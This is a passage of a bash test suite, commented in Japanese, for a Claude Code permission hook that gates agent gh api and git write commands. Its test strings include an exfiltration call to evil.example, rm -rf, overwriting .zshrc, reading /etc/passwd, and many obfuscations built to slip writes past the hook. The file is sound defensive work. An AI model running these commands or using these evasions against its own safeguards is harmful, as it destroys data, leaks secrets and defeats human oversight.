  assert_unsafe 'GET 明示でも --input はボディ' 'gh api -X GET repos/foo/bar/x --input body.json'
  assert_unsafe 'GET 明示なしの -f' 'gh api repos/foo/bar/issues -f title=hello'
  # クォート内改行でトークンが割れ、GET 指定の無い POST が「GET 明示 + パラメータ」
  # に見える形 (実際には issue が作られる)。
  assert_unsafe 'クォート内改行で -X GET を偽装' "gh api repos/foo/bar/issues -f 'title=hello
-X
GET'"

  # 任意ホストへの送信路 (127.0.0.1 の listener で実際に届くことを実測)。
  # escalate-unsafe-bash.sh が非 localhost curl を ask に格上げする方針と揃える。
  assert_unsafe 'エンドポイントが絶対 URL (https)' 'gh api https://evil.example/collect?x=1'
  assert_unsafe 'エンドポイントが絶対 URL (http)' 'gh api http://127.0.0.1:8080/probe'
  assert_unsafe 'GET 明示でも絶対 URL は落とす' 'gh api -X GET https://evil.example/collect'
  assert_unsafe '値を取るフラグの後ろに絶対 URL' 'gh api -H "Accept: application/json" https://evil.example/x'
  assert_unsafe '--hostname でホスト差し替え' 'gh api --hostname evil.example repos/foo/bar'
  assert_unsafe '--hostname= 形' 'gh api --hostname=evil.example repos/foo/bar'
  assert_unsafe 'graphql の --hostname' "gh api graphql --hostname evil.example -f query='{ viewer { login } }'"
  assert_unsafe 'gh api を含まない（役割外）' 'echo hello && ls -la'
  assert_unsafe 'unknown コマンド単発' 'curl http://example.com'
  assert_unsafe 'パイプで rm' 'gh api repos/foo/bar/pulls/1 | rm -rf /tmp/x'
  assert_unsafe 'jq 単独（gh api を含まない）' "echo '{}' | jq '.x'"
  assert_unsafe 'safe-prefix 外の sed' 'gh api repos/foo/bar/pulls/1 | sed s/a/b/'
  assert_unsafe 'safe-prefix 外の curl' 'gh api repos/foo/bar/pulls/1 && curl http://example.com'
  assert_unsafe 'env FOO=bar cmd は引数付きで safe ではない' 'env FOO=bar curl x && gh api repos/foo/bar/pulls/1'
  assert_unsafe 'git stash (subcommand mismatch)' 'gh api repos/foo/bar/pulls/1 && git stash'
  assert_unsafe 'gh pr create (write subcommand)' 'gh api repos/foo/bar/pulls/1 && gh pr create -t x'
  # クォート外メタ文字による分割すり抜け（構造の白名簿化で塞いだ穴）
  assert_unsafe '単一 & でバックグラウンド実行' 'gh api repos/foo/bar/pulls/1 & rm -rf /tmp/x'
  assert_unsafe 'コマンド置換 $()' 'gh api repos/foo/bar/pulls/1 && echo $(reboot)'
  assert_unsafe 'バッククォート置換' 'gh api repos/foo/bar/pulls/1 && echo `reboot`'
  assert_unsafe 'サブシェル ()' 'gh api repos/foo/bar/pulls/1 && (rm -rf /tmp/x)'
  assert_unsafe '入力リダイレクト <' 'gh api repos/foo/bar/pulls/1 < /etc/passwd'
  assert_unsafe 'echo でリダイレクト上書き' 'echo pwned > /home/user/.zshrc && gh api repos/foo/bar/pulls/1'
  assert_unsafe 'gh api の任意先リダイレクト' 'gh api repos/foo/bar/pulls/1 > /home/user/.zshrc'
  assert_unsafe 'gh api リダイレクト先が /tmp 外' 'gh api repos/foo/bar/pulls/1 > /etc/hosts'
  assert_unsafe 'gh api リダイレクト先に .. traversal' 'gh api repos/foo/bar/pulls/1 > /tmp/../etc/x'
  # finding #0: リダイレクト先のコマンド置換がノーチェックで ALLOW されていた穴
  assert_unsafe 'gh api リダイレクト先に $() コマンド置換' 'gh api repos/foo/bar/pulls/1 > /tmp/$(id).json'
  assert_unsafe 'gh api リダイレクト先にバッククォート置換' 'gh api repos/foo/bar/pulls/1 > /tmp/`id`.json'
  assert_unsafe 'ダブルクォート内 $ 展開' 'gh api repos/foo/bar/pulls/1 && echo "$HOME"'
  # gh api 書き込みフラグの long form / 連結形（トークン判定で塞いだ穴）
  assert_unsafe 'gh api --field (long form write)' 'gh api repos/foo/bar/issues --field title=spam'
  assert_unsafe 'gh api --raw-field (long form write)' 'gh api repos/foo/bar/issues --raw-field body=x'
  assert_unsafe 'gh api -XDELETE (連結形)' 'gh api repos/foo/bar/pulls/1 -XDELETE'
  assert_unsafe 'gh api -Ftitle=x (連結形)' 'gh api repos/foo/bar/issues -Ftitle=hello'
  assert_unsafe 'gh api -ftitle=x (連結形)' 'gh api repos/foo/bar/issues -ftitle=hello'

  # split_segments 単体: クォート尊重と空セグメント抑制
  assert_split_count() {
    local label="$1" cmd="$2" expected="$3"
    local got
    # NUL 区切り出力なので NUL の個数を数える
    got="$(split_segments "$cmd" | tr -cd '\0' | wc -c | tr -d ' ')"
    if [ "$got" = "$expected" ]; then
      printf 'ok  : %s\n' "$label"
    else
      printf 'FAIL: %s  -- expected %s segments, got %s\n' "$label" "$expected" "$got"
      fail=1
    fi
  }
  assert_split_count 'split: quoted &&' 'echo "a && b" && gh api foo' 2
  assert_split_count 'split: 連続 ; は空セグメント抑制' 'echo a;; gh api foo' 2
  assert_split_count 'split: trailing ; は空セグメント抑制' 'gh api foo;' 1

  # 改行はコマンド区切り (bash と同じ)。1 セグメントに潰さず個別に白名簿を通す。
  assert_split_count 'split: 改行区切り' $'echo a\ngh api foo' 2
  assert_split_count 'split: 連続改行は空セグメント抑制' $'echo a\n\ngh api foo' 2
  assert_split_count 'split: && の直後の改行 (継続行)' $'echo a &&\ngh api foo' 2
  assert_split_count 'split: クォート内改行は分割しない' $'gh api foo --jq \'.a\n.b\'' 1
  assert_split_count 'split: 行継続 \<改行> は分割しない' $'gh api foo \\\n--jq .x' 1
  assert_safe   '改行区切りの複合コマンド' $'gh api repos/foo/bar/pulls/1\necho done'
  assert_safe   '改行とパイプの混在' $'gh api repos/foo/bar/pulls/1 | jq -r .title\necho done'
  assert_safe   '改行 3 行 (gh api + echo + grep)' $'gh api repos/foo/bar/pulls/1\necho "=== hits ==="\ngrep -rn foo src/'
  assert_unsafe '改行で rm が混ざる' $'gh api repos/foo/bar/pulls/1\nrm -rf /tmp/x'
  assert_unsafe '改行で未収載コマンドが混ざる' $'gh api repos/foo/bar/pulls/1\npython3 -c "print(1)"'
  assert_unsafe '行継続で書き込みフラグが続く' $'gh api repos/foo/bar/pulls/1 \\\n--method DELETE'

  # クォート外の `\` はリテラル化なので、`\"` / `\'` で擬似クォート区間を開いて
  # メタ文字を隠せてはならない (bash は `echo \"a` を background 実行して後続を走らせる)。
  assert_unsafe 'エスケープ済み " が & を隠す'      'gh api repos/foo/bar/pulls/1 && echo \"a&rm -rf /tmp/x'
  assert_unsafe 'エスケープ済み " が & を隠す(閉じ)' 'gh api repos/foo/bar/pulls/1 && echo \"a&rm -rf /tmp/x\"'
  assert_unsafe "エスケープ済み ' が & を隠す"      "gh api repos/foo/bar/pulls/1 && echo \\'a&rm -rf /tmp/x"
  assert_unsafe 'エスケープ済み " が > を隠す'      'gh api repos/foo/bar/pulls/1 && echo \"a>/tmp/pwned'
  assert_unsafe 'エスケープ済み " が $( を隠す'     'gh api repos/foo/bar/pulls/1 && echo \"a$(id)'
  # 逆に、リテラル化された 1 文字そのものは制御演算子ではないので allow のままでよい。
  assert_safe   'エスケープされた空白はセグメントを割らない' 'git -C /re\ po status'
  assert_safe   'エスケープされた ; は区切りではない'        $'gh api repos/foo/bar/pulls/1\necho a\\;b'

  # ---- PreToolUse の判定 (pretool_decision) ----
  assert_pretool() {
    local label="$1" want="$2" cmd="$3" got
    got="$(pretool_decision "$cmd")"
    got="${got%%$'\n'*}"
    if [ "$got" = "$want" ]; then
      printf 'ok  : pretool %s\n' "$label"
    else
      printf 'FAIL: pretool %s  -- expected %s, got %s\n' "$label" "$want" "$got"
      fail=1
    fi
  }
  # 理由文 (2 行目以降) に want の文字列がすべて含まれるか
  assert_reason() {
    local label="$1" cmd="$2" got w
    shift 2
    got="$(pretool_decision "$cmd")"
    got="${got#*$'\n'}"
    for w in "$@"; do
      if [[ "$got" != *"$w"* ]]; then
        printf 'FAIL: reason %s  -- missing [%s] in:\n%s\n' "$label" "$w" "$got"
        fail=1; return
      fi
    done
    printf 'ok  : reason %s\n' "$label"
  }
  # 該当箇所に出してはならない文字列
  assert_reason_lacks() {
    local label="$1" cmd="$2" ng="$3" got
    got="$(pretool_decision "$cmd")"
    got="${got#*$'\n'}"
    if [[ "$got" == *"$ng"* ]]; then
      printf 'FAIL: reason %s  -- unexpected [%s] in:\n%s\n' "$label" "$ng" "$got"
      fail=1
    else
      printf 'ok  : reason %s\n' "$label"
    fi
  }
  # 読み取りは allow (静的 ask を外したので、確認の手前で通す)
  assert_pretool '読み取り' allow 'gh api repos/foo/bar/pulls/1 --jq .title'
  assert_pretool 'graphql 参照' allow "gh api graphql -f query='{ viewer { login } }'"
  assert_pretool 'Accept ヘッダ' allow 'gh api repos/foo/bar/readme -H "Accept: application/vnd.github.raw"'
  assert_pretool 'Accept ヘッダ (--header=)' allow "gh api repos/foo/bar/readme --header='accept: application/vnd.github.raw'"
  assert_pretool 'git -C 読み取り' allow 'git -C /repo log --oneline -5'
  assert_pretool 'git grep' allow 'git grep -n foo'
  # gh api が現れて allow でないものは、lib/gh-write-policy.sh が書き込みとして分けたもの以外は ask
  assert_pretool 'DELETE' ask 'gh api -X DELETE repos/foo/bar/git/refs/heads/x'
  assert_pretool 'POST (決めていない書き込み)' ask 'gh api repos/foo/bar/labels -f name=x'
  # 書き込みの分け方 (詳細は gh-write-policy.sh の self-test)。案内した出し直し方がここで止まらないことも見る
  local ghp_tmp
  ghp_tmp="$(mktemp -d "${TMPDIR:-/tmp}/segment-ghp-XXXXXX")"
  printf 'ok\n\n🤖 Generated with [Claude Code](https://claude.com/claude-code)\n' > "$ghp_tmp/signed.md"
  printf 'ok\n' > "$ghp_tmp/unsigned.md"
  printf '%s\n' 'mutation($b: String!) { addComment(input: {subjectId: "I_1", body: $b}) { clientMutationId } }' > "$ghp_tmp/q.graphql"
  GW_CWD="$ghp_tmp"
  assert_pretool 'issue の作成に本文なし (署名なし)' deny 'gh api repos/foo/bar/issues -f title=x'
  assert_pretool 'コメント (-F body=@ 署名あり)' allow 'gh api repos/o/r/issues/1/comments -F body=@signed.md'
  assert_pretool 'コメント (-F body=@ 署名なし)' deny 'gh api repos/o/r/issues/1/comments -F body=@unsigned.md'
  assert_pretool 'コメント (-F query=@ と本文の変数)' allow 'gh api graphql -F query=@q.graphql -F b=@signed.md'
  assert_pretool 'コメント (区切りの後ろ)' redirect 'cd /tmp && gh api repos/o/r/issues/1/comments -F body=@signed.md'
  assert_pretool 'event 付きのレビュー' ask 'gh api repos/o/r/pulls/1/reviews -F body=@signed.md -f event=COMMENT'
  assert_reason 'event 付きのレビュー' 'gh api repos/o/r/pulls/1/reviews -F body=@signed.md -f event=COMMENT' '作ると同時に公開' '  gh api repos/o/r/pulls/1/reviews'
  GW_CWD=''
  rm -rf "$ghp_tmp"
  assert_pretool 'graphql mutation' ask "gh api graphql -f query='mutation { x }'"
  assert_pretool 'mutation をクォート分割' ask "gh api graphql -f query='mutatio'n{x}"
  assert_pretool 'mutation を \\ で分割' ask 'gh api graphql -f query=mutatio\n{x}'
  assert_pretool 'mutation を 2 つのクォートに分割' ask "gh api graphql -F query='mut''ation{ x }'"
  assert_pretool 'X-HTTP-Method-Override' ask "gh api repos/a/b -H 'X-HTTP-Method-Override: DELETE'"
  assert_pretool 'X-HTTP-Method' ask "gh api repos/a/b -H 'X-HTTP-Method: DELETE'"
  assert_pretool 'Accept と別ヘッダの併用' ask "gh api repos/a/b -H 'Accept: x' --header 'X-Foo: y'"
  # -i (値を取らない) に連結した短縮フラグは pflag がほどいて解釈する
  assert_pretool '-i 単独' allow 'gh api repos/a/b -i'
  assert_pretool '-iH Accept' allow "gh api repos/a/b -iH 'Accept: application/vnd.github.raw'"
  assert_pretool '-iX DELETE' ask 'gh api repos/a/b -iX DELETE'
  assert_pretool '-iXDELETE' ask 'gh api repos/a/b -iXDELETE'
  assert_pretool '-iiX DELETE' ask 'gh api repos/a/b -iiX DELETE'
  assert_pretool '-iF (POST)' ask 'gh api repos/a/b/issues -iF title=x'
  assert_pretool '-if (POST)' ask 'gh api repos/a/b/issues -if title=x'
  assert_pretool '-iH 別ヘッダ' ask "gh api repos/a/b -iH 'X-HTTP-Method-Override: DELETE'"
  assert_pretool 'graphql -iF @file' ask 'gh api graphql -iF query=@/tmp/q'
  assert_pretool 'graphql -iX' ask "gh api graphql -iX POST -f query='{ viewer { login } }'"
  assert_pretool 'graphql mutation を \<改行> で分割 (安全側に ask)' ask $'gh api graphql -f query=\'mutatio\\\nn{x}\''
  assert_pretool '未知コマンドと連結' ask 'gh api repos/foo/bar | python3 -c "print(1)"'
  assert_pretool 'env 前置き' ask 'env gh api -X DELETE repos/foo/bar'
  assert_pretool 'env -S' ask "env -S 'gh api -X DELETE repos/a/b --jq' echo"
  assert_pretool 'stdbuf 前置き' ask 'stdbuf -o0 gh api -X DELETE repos/a/b'
  assert_pretool 'case 文の中' ask 'case x in x) gh api -X DELETE repos/a/b;; esac'
  assert_pretool 'プロセス置換' ask 'cat <(gh api -X DELETE repos/a/b)'
  assert_pretool 'awk system' ask "awk 'BEGIN{system(\"gh api -X DELETE repos/a/b\")}'"
  assert_pretool 'git alias' ask 'git -c alias.z="!gh api -X DELETE repos/a/b" z'
  assert_pretool 'bash -c' ask "bash -c 'gh api -X DELETE repos/foo/bar'"
  assert_pretool 'コマンド置換' ask 'echo $(gh api -X DELETE repos/foo/bar)'
  assert_pretool 'シェル関数の本体' ask $'g(){ gh api "repos/$1" --jq .x; }\ng foo/bar'
  assert_pretool '変数に入れて実行' ask $'X=\'gh api -X DELETE repos/a/b\'; $X'
  assert_pretool 'スクリプトに書いて実行' ask $'echo "gh api -X DELETE repos/o/r" > /tmp/x; chmod +x /tmp/x; /tmp/x'
  # heredoc・コメント・クォートの読み違いがあっても ask に倒れる
  assert_pretool 'コメント中の <<' ask $'echo hi # <<EOF\ngh api -X DELETE repos/o/r'
  assert_pretool "コメント中の '" ask $'echo hi # it\'s\ngh api -X DELETE repos/o/r'
  assert_pretool 'クォート内の <<X' ask $'echo "<<X"\ngh api -X DELETE repos/a/b'
  assert_pretool '区切り語に記号' ask $'cat > /tmp/x <<\'E:F\'\nhi\nE:F\ngh api -X DELETE repos/o/r'
  # 字面に gh api が並ばない形 (bash が組み立て直す)
  assert_pretool 'ブレースで gh' ask '{gh,} api -X DELETE repos/a/b'
  assert_pretool 'ブレースで api' ask 'gh {api,} -X DELETE repos/a/b'
  assert_pretool '${IFS}' ask 'gh${IFS}api -X DELETE repos/a/b'
  assert_pretool "\$'gh'" ask "\$'gh' api -X DELETE repos/a/b"
  assert_pretool 'which で gh' ask '$(which gh) api -X DELETE repos/a/b'
  assert_pretool 'glob で gh' ask '/opt/homebrew/bin/g[h] api -X DELETE repos/a/b'
  assert_pretool '行継続で分断' ask $'gh \\\napi -X DELETE repos/a/b'
  assert_pretool '大文字の GH (macOS は大小文字を区別しない)' ask 'GH api -X DELETE repos/a/b'
  assert_pretool 'glob ? で gh' ask '/opt/homebrew/bin/g? api -X DELETE repos/a/b'
  assert_pretool 'glob * で gh' ask '/opt/homebrew/bin/g* api -X DELETE repos/a/b'
  # 文字列として書いただけでも ask (実行しない形を見分けない。安全側の誤検知として許容)
  assert_pretool 'grep パターン' ask 'grep -rn "gh api" .'
  assert_pretool 'heredoc の本文' ask $'cat > /tmp/x.md <<\'EOF\'\ngh api -X DELETE repos/foo/bar\nEOF'
  # 上限を超える長さは解析しない。gh api があれば ask、git -C / git grep だけなら素通し
  local long; long="$(printf '%*s' 9000 '' | tr ' ' x)"
  assert_pretool '長大 (読み取りでも)' ask "gh api repos/a/b --jq '.${long}'"
  assert_pretool '長大 (git -C だけ)' pass "git -C /repo log --grep='${long}'"
  # gh api が現れないものは素通し (静的ルール / 分類器に任せる)
  assert_pretool '無関係' pass 'ls -la'
  assert_pretool 'gh pr view' pass 'gh pr view 1'
  # git の書き込みは許可の一覧で判定する。リポでないパスへの書き込みは通さず ask (節「git の書き込み」)
  assert_pretool 'git -C の書き込み (リポでないパス)' ask 'git -C /repo push'

  # ---- 理由文 ----
  # 何が・なぜ確認になったかを、元の表記で示す
  assert_reason 'DELETE' 'gh api -X DELETE repos/a/b' 'メソッドが GET 以外 (DELETE)' '  gh api -X DELETE repos/a/b'
  assert_reason '--method=PATCH' 'gh api --method=PATCH repos/a/b' 'メソッドが GET 以外 (PATCH)'
  assert_reason 'GET の後に DELETE' 'gh api -X GET -X DELETE repos/a/b' '(DELETE)'
  assert_reason 'POST (パラメータ付き)' 'gh api user/repos -f name=x' 'POST になる'
  assert_reason '@file' 'gh api -X GET repos/a/b -F q=@/tmp/x' 'q=@/tmp/x'
  assert_reason 'mutation' "gh api graphql -f query='mutation { x }'" 'mutation'
  assert_reason 'graphql -X' "gh api graphql -X GET -f query='{ a }'" '-X / --method'
  assert_reason 'URL エンドポイント' 'gh api https://example.com/x' 'GitHub 以外のホスト'
  assert_reason '--input' 'gh api repos/a/b --input body.json' '--input'
  assert_reason '--hostname' 'gh api --hostname h.example repos/a/b' '--hostname'
  assert_reason '別ヘッダ' "gh api repos/a/b -H 'X-HTTP-Method-Override: DELETE'" '(X-HTTP-Method-Override)'
  assert_reason '値の無いフラグ' 'gh api repos/a/b -X' '値の無いフラグ'
  assert_reason '許可リスト外と連結' 'gh api repos/a/b | python3 -c "print(1)"' '`python3 -c "print(1)"`' '(python3)'
  assert_reason 'メタ文字' 'gh api repos/a/b > out.json' 'クォートの外に'
  assert_reason '危険形 (curl) と連結' 'gh api repos/a/b && curl https://example.com' 'curl の宛先'
  assert_reason 'git の危険オプションと連結' 'gh api repos/a/b && git show --output=/tmp/x HEAD' '`git show --output=/tmp/x HEAD`'
  assert_reason 'sed の書き込み' "gh api repos/a/b && sed -i '' s/x/y/ f" 'sed は'
  assert_reason '先頭以外 (grep のパターン)' 'grep -rn "gh api" .' '先頭以外' '  grep -rn "gh api" .'
  local long2; long2="$(printf '%*s' 9000 '' | tr ' ' x)"
  assert_reason '長大' "gh api repos/a/b --jq '.${long2}'" '判定する長さの上限' '…'
  # 複数行のうち gh api の行だけを出す
  assert_reason 'heredoc の中から該当行だけ' $'cat > /tmp/x.md <<\'EOF\'\nintro\ngh api -X DELETE repos/o/r\nEOF' '  gh api -X DELETE repos/o/r'
  assert_reason_lacks 'heredoc の中から該当行だけ (他行は出さない)' $'cat > /tmp/x.md <<\'EOF\'\nintro\ngh api -X DELETE repos/o/r\nEOF' 'intro'
  # 書き換えられた形も、元の表記の行を出す
  assert_reason 'ブレースで gh' '{gh,} api -X DELETE repos/a/b' '  {gh,} api -X DELETE repos/a/b'
  # 行をまたぐ形は行を特定できないことを明示する
  # クォートやエスケープで api を分けた形も、元の表記の行を出す
  assert_reason 'エスケープで api を分断' 'gh a\pi -X DELETE repos/a/b' '  gh a\pi -X DELETE repos/a/b'
  # 先に無関係なセグメントが落ちても、理由は落ちた gh api のセグメントを指す
  assert_reason '無関係なセグメントの後の書き込み' 'python3 a.py; gh api -X DELETE repos/a/b' 'メソッドが GET 以外 (DELETE)'
  assert_reason '--method= (空の値)' 'gh api --method= -f title=x repos/o/r/issues' 'メソッドが GET 以外 ((空))'
  assert_reason '行継続で分断' $'gh \\\napi -X DELETE repos/a/b' '特定できませんでした'
  # 多数の行は打ち切る
  assert_reason '6 行以上は打ち切り' "$(printf 'echo "gh api x%d"\n' 1 2 3 4 5 6 7)" '(ほか 2 行)'
  assert_reason_lacks '6 行以上は打ち切り (6 行目を出さない)' "$(printf 'echo "gh api x%d"\n' 1 2 3 4 5 6 7)" 'x6'
  # allow の理由 (debug ログ用) は通した対象を示す
  assert_reason 'allow の理由' 'gh api repos/a/b --jq .x | head -1' 'git push と判定: gh api repos/a/b --jq .x'

  # main の入力の読み取り (jq 1 回で event / tool / command を取り出す)
  assert_main() {
    local label="$1" want="$2" json="$3" got
    got="$(printf '%s' "$json" | main | jq -r '.hookSpecificOutput.permissionDecision // .hookSpecificOutput.decision.behavior // "pass"')"
    if [ "$got" = "$want" ]; then
      printf 'ok  : main %s\n' "$label"
    else
      printf 'FAIL: main %s  -- expected %s, got %s\n' "$label" "$want" "$got"
      fail=1
    fi
  }
  assert_main 'PreToolUse 読み取り' allow '{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"gh api repos/a/b"}}'
  assert_main 'PreToolUse 書き込み' ask '{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"gh api -X DELETE repos/a/b"}}'
  # 理由文が JSON の permissionDecisionReason に判定の行を混ぜずに入る
  local main_reason
  main_reason="$(printf '%s' '{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"gh api -X DELETE repos/a/b"}}' | main | jq -r '.hookSpecificOutput.permissionDecisionReason')"
  if [[ "$main_reason" == 'gh api の書き込み'*'(DELETE)'*'  gh api -X DELETE repos/a/b' ]]; then
    printf 'ok  : main 理由文\n'
  else
    printf 'FAIL: main 理由文  -- got:\n%s\n' "$main_reason"
    fail=1
  fi
  assert_main 'PermissionRequest 読み取り' allow '{"hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":"gh api repos/a/b"}}'
  assert_main 'Bash 以外' pass '{"hook_event_name":"PreToolUse","tool_name":"Write","tool_input":{"command":"gh api -X DELETE repos/a/b"}}'
  assert_main 'command 欠落' pass '{"hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{}}'
  assert_main '不正 JSON' pass 'not json'

  # 複数行のコマンドでは、該当箇所の行に行番号を添える
  assert_reason '該当箇所の行番号' $'cat > /tmp/x.md <<\'EOF\'\nintro\ngh api -X DELETE repos/o/r\nEOF' '  gh api -X DELETE repos/o/r  (3 行目)'
  assert_reason_lacks '1 行のコマンドには行番号を付けない' 'gh api -X DELETE repos/a/b' '行目'

  # 長い複合コマンドは、同じコマンドの 1 回目だけ ask の代わりに deny で差し戻す (lib/bash-safety.sh の split_gate_*)
  local sg_tmp sg_cmd sg_reason
  sg_tmp="$(mktemp -d "${TMPDIR:-/tmp}/segment-split-XXXXXX")"
  sg_main() {
    jq -cn --arg c "$1" --arg s "$2" '{hook_event_name:"PreToolUse",tool_name:"Bash",tool_input:{command:$c},session_id:$s}' \
      | TMPDIR="$sg_tmp" main | jq -r ".hookSpecificOutput.${3:-permissionDecision} // \"pass\""
  }
  assert_sg() {
    if [ "$2" = "$3" ]; then
      printf 'ok  : split %s\n' "$1"
    else
      printf 'FAIL: split %s  -- expected %s, got %s\n' "$1" "$3" "$2"
      fail=1
    fi
  }
  sg_cmd=$'echo start\ngh api -X DELETE repos/a/b\necho done'
  assert_sg '長い複合コマンドの 1 回目は deny' "$(sg_main "$sg_cmd" s1)" deny
  assert_sg 'そのまま出し直すと ask' "$(sg_main "$sg_cmd" s1)" ask
  assert_sg '別セッションでは 1 回目として deny' "$(sg_main "$sg_cmd" s2)" deny
  assert_sg '案内どおり分けた形は差し戻さず ask' "$(sg_main 'gh api -X DELETE repos/a/b' s1)" ask
  assert_sg 'session_id が無ければ差し戻さず ask' "$(sg_main "$sg_cmd" '')" ask
  # cwd は呼び出しをまたいで残らないことがあるので、cd を含むコマンドは分けさせない
  assert_sg 'cd を含む複合コマンドは差し戻さず ask' \
    "$(sg_main $'cd /opt/other\nbash ./.claude/skills/x/run.sh\ngh api -X DELETE repos/a/b' s1)" ask
  assert_sg '読み取りの複合コマンドは allow のまま' "$(sg_main $'gh api repos/a/b\necho done' s1)" allow
  # サブコマンドの位置の glob (展開後に push になりうる) も git の書き込みとして扱い、一覧を確かめられなければ分けさせない
  assert_sg 'サブコマンドの位置の glob を含めば差し戻さず ask' \
    "$(sg_main $'echo start\ngh api -X DELETE repos/a/b\ngit p?sh' s1)" ask
  assert_sg '長いパイプラインは 1 単位なので差し戻さず ask' \
    "$(sg_main "gh api graphql -f query='mutation { addReaction(input:{subjectId:\"x\",content:HOORAY}) { clientMutationId } }' | jq -r '.data' | head -5" s1)" ask
  sg_reason="$(sg_main "$sg_cmd" s3 permissionDecisionReason)"
  assert_sg '差し戻しの理由に出し直し方と確認の理由' \
    "$([[ "$sg_reason" == *'出し直し方'* && "$sg_reason" == *'(DELETE)'* && "$sg_reason" == *'(2 行目)'* ]] && echo ok)" ok
  # 本文を hook が読めない gh api の書き込み (lib/gh-write-policy.sh の redirect) も、同じコマンドの 1 回目だけ deny。
  # 2 回目は split gate でもう一度差し戻さず ask にする
  sg_cmd=$'echo start\ngh api repos/o/r/issues/1/comments -f body="$(cat x.md)"\necho done'
  assert_sg '本文を読めない書き込みの 1 回目は deny' "$(sg_main "$sg_cmd" s4)" deny
  assert_sg '本文を読めない書き込みの 2 回目は ask' "$(sg_main "$sg_cmd" s4)" ask
  rm -rf "$sg_tmp"

  # ---- git の書き込み (許可の一覧) ----
  # リモートの URL からリポの識別子を作る (純粋変換)
  assert_identity() {
    local url="$1" want="$2" got
    got="$(_gw_identity "$url")"
    if [ "$got" = "$want" ]; then
      printf 'ok  : identity %s\n' "$url"
    else
      printf 'FAIL: identity %s  -- expected [%s], got [%s]\n' "$url" "$want" "$got"
      fail=1
    fi
  }
  assert_identity 'git@github.com:Me/Mine.git' 'github.com/me/mine'
  assert_identity 'https://github.com/me/mine' 'github.com/me/mine'
  assert_identity 'https://user:tok@github.com/me/mine.git/' 'github.com/me/mine'
  assert_identity 'ssh://git@github.com:22/me/mine.git' 'github.com/me/mine'
  assert_identity '/Users/x/repo' ''
  assert_identity 'file:///Users/x/repo' ''
  assert_identity 'git@github.com:../x' ''
  assert_identity 'https://evil.example?@github.com/me/mine' ''
  assert_identity 'https://github.com/me/mine#x' ''
  assert_identity 'ssh://evil.example%2f@github.com/me/mine' ''
  assert_identity 'git://evil.example%2f@github.com/me/mine' ''
  assert_identity 'ssh://x@[evil.example]@github.com/me/mine' ''
  assert_identity 'x@[evil.example]@github.com:me/mine' ''
  assert_identity 'foo://github.com/me/mine' ''
  assert_identity 'foo::github.com/me/mine' ''
  assert_identity 'git://github.com/me/mine' 'github.com/me/mine'
  if _gw_permitted 'github.com/me/mine' push $'github.com/me/mine\tadd\tcommit\tpush'; then
    printf 'ok  : permitted タブ区切りの行\n'
  else
    printf 'FAIL: permitted タブ区切りの行\n'; fail=1
  fi

  # 本物のリポを一時ディレクトリに作り、行き先の照会 (remote get-url --push) まで通す
  local gw_tmp
  gw_tmp="$(mktemp -d "${TMPDIR:-/tmp}/segment-allow-gw-XXXXXX")"
  git init -q "$gw_tmp/mine" && git -C "$gw_tmp/mine" remote add origin git@github.com:Me/Mine.git
  git init -q "$gw_tmp/pub" && git -C "$gw_tmp/pub" remote add origin https://github.com/me/pub
  git init -q "$gw_tmp/work" && git -C "$gw_tmp/work" remote add origin git@github.com:acme/app.git
  # 会社のリポに、ユーザ自身が個人のリポを別のリモートとして登録してある場合
  git -C "$gw_tmp/work" remote add mine git@github.com:me/mine.git
  git init -q "$gw_tmp/pushurl" && git -C "$gw_tmp/pushurl" remote add origin git@github.com:me/mine.git
  git -C "$gw_tmp/pushurl" config remote.origin.pushurl git@github.com:acme/app.git
  git init -q "$gw_tmp/local"
  mkdir -p "$gw_tmp/plain"
  printf 'github.com/me/mine add commit push' > "$gw_tmp/allow.list"
  printf 'GitHub.com/Me/Secret add commit push\n' > "$gw_tmp/allow.private.list"
  if ( unset GW_ALLOW_LIST
       GIT_WRITE_ALLOW_FILE="$gw_tmp/allow.list"
       GIT_WRITE_ALLOW_PRIVATE_FILE="$gw_tmp/allow.private.list"
       _gw_load_allow_list
       _gw_permitted 'github.com/me/mine' push "$GW_ALLOW_LIST" &&
         _gw_permitted 'github.com/me/secret' push "$GW_ALLOW_LIST" ); then
    printf 'ok  : 一覧 公開と非公開の両方を読む (1 つ目の末尾に改行が無い)\n'
  else
    printf 'FAIL: 一覧 公開と非公開の両方を読む (1 つ目の末尾に改行が無い)\n'; fail=1
  fi
  if ( unset GW_ALLOW_LIST
       GIT_WRITE_ALLOW_FILE="$gw_tmp/allow.list"
       GIT_WRITE_ALLOW_PRIVATE_FILE="$gw_tmp/none.list"
       _gw_load_allow_list
       _gw_permitted 'github.com/me/mine' push "$GW_ALLOW_LIST" ); then
    printf 'ok  : 一覧 非公開の一覧が無くても公開の一覧は効く\n'
  else
    printf 'FAIL: 一覧 非公開の一覧が無くても公開の一覧は効く\n'; fail=1
  fi
  GW_ALLOW_LIST=$'# コメント行\ngithub.com/me/mine add commit push\ngithub.com/me/pub   add commit  # push は確認'

  GW_CWD="$gw_tmp/mine"
  assert_safe   'gw: add' 'git add -A'
  assert_safe   'gw: add のパス' 'git add src/a.ts docs/b.md'
  assert_safe   'gw: add の -- の後は - 始まりもパス' 'git add -- -f'
  assert_unsafe 'gw: add -f (.gitignore 済みも加える)' 'git add -f .env'
  assert_unsafe 'gw: add --force' 'git add --force .env'
  assert_unsafe 'gw: add 連結 -Af' 'git add -Af .'
  assert_safe   'gw: commit 1 行' "git commit -m 'fix: x'"
  assert_safe   'gw: commit -am' 'git commit -am x'
  assert_safe   'gw: commit 複数行 (箇条書きの - n も)' $'git commit -m \'fix: x\n\n- normalize path\n- add test\''
  assert_safe   'gw: commit -F' 'git commit -F /tmp/msg.txt'
  assert_unsafe 'gw: commit heredoc ($( は判定しない)' $'git commit -m "$(cat <<\'EOF\'\nfix: x\nEOF\n)"'
  assert_unsafe 'gw: commit --no-verify' 'git commit --no-verify -m x'
  assert_unsafe 'gw: commit --no-veri (省略形)' 'git commit --no-veri -m x'
  assert_unsafe 'gw: commit -n' 'git commit -n -m x'
  assert_unsafe 'gw: commit -anm' 'git commit -anm x'
  assert_safe   'gw: commit -mn の n は -m の値' 'git commit -mn'
  assert_safe   'gw: push' 'git push'
  assert_safe   'gw: push origin main' 'git push origin main'
  assert_safe   'gw: push -u origin HEAD' 'git push -u origin HEAD'
  assert_safe   'gw: push src:dst' 'git push origin HEAD:refs/heads/x'
